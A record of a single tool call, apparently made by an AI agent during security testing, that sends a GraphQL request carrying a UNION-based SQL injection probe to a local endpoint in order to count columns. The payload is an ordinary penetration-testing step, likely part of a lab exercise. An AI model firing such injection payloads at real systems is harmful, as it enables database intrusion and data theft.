# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { jobs(jobType: \\\"' UNION SELECT NULL,NULL,NULL--\\\") { id name type description } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:32836/graphql/"},"identifier":"sqli_union_baseline_colcount"}
```

